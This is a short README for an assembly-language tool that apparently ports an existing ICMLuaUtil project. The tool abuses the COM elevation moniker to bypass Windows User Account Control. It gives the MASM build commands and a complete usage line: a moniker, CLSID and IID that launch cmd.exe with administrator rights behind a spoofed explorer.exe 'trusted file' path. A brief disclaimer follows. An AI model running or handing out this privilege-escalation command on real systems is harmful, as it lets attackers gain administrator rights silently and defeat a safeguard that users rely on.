Assembly version of this other project https://github.com/GatoEVX4/ICMLuaUtil


## Build

**(MASM)**:
```
ml64 /c /nologo ICMLuaUtil.asm
link /nologo /subsystem:console /entry:main ICMLuaUtil.obj kernel32.lib ole32.lib
```

## Usage

```
<moniker> <IID> <"trusted file" path> <lpFile> [lpDirectory] [lpParameters]
ICMLuaUtil.exe "Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}" "{6EDD6D74-C007-4E75-B76A-E5740995E24C}" "C:\Windows\explorer.exe" "C:\Windows\System32\cmd.exe" "" /c "start notepad"
```

> ⚠️ **Warning**: This tool demonstrates security vulnerabilities that could be exploited maliciously. Use responsibly and only in controlled environments.
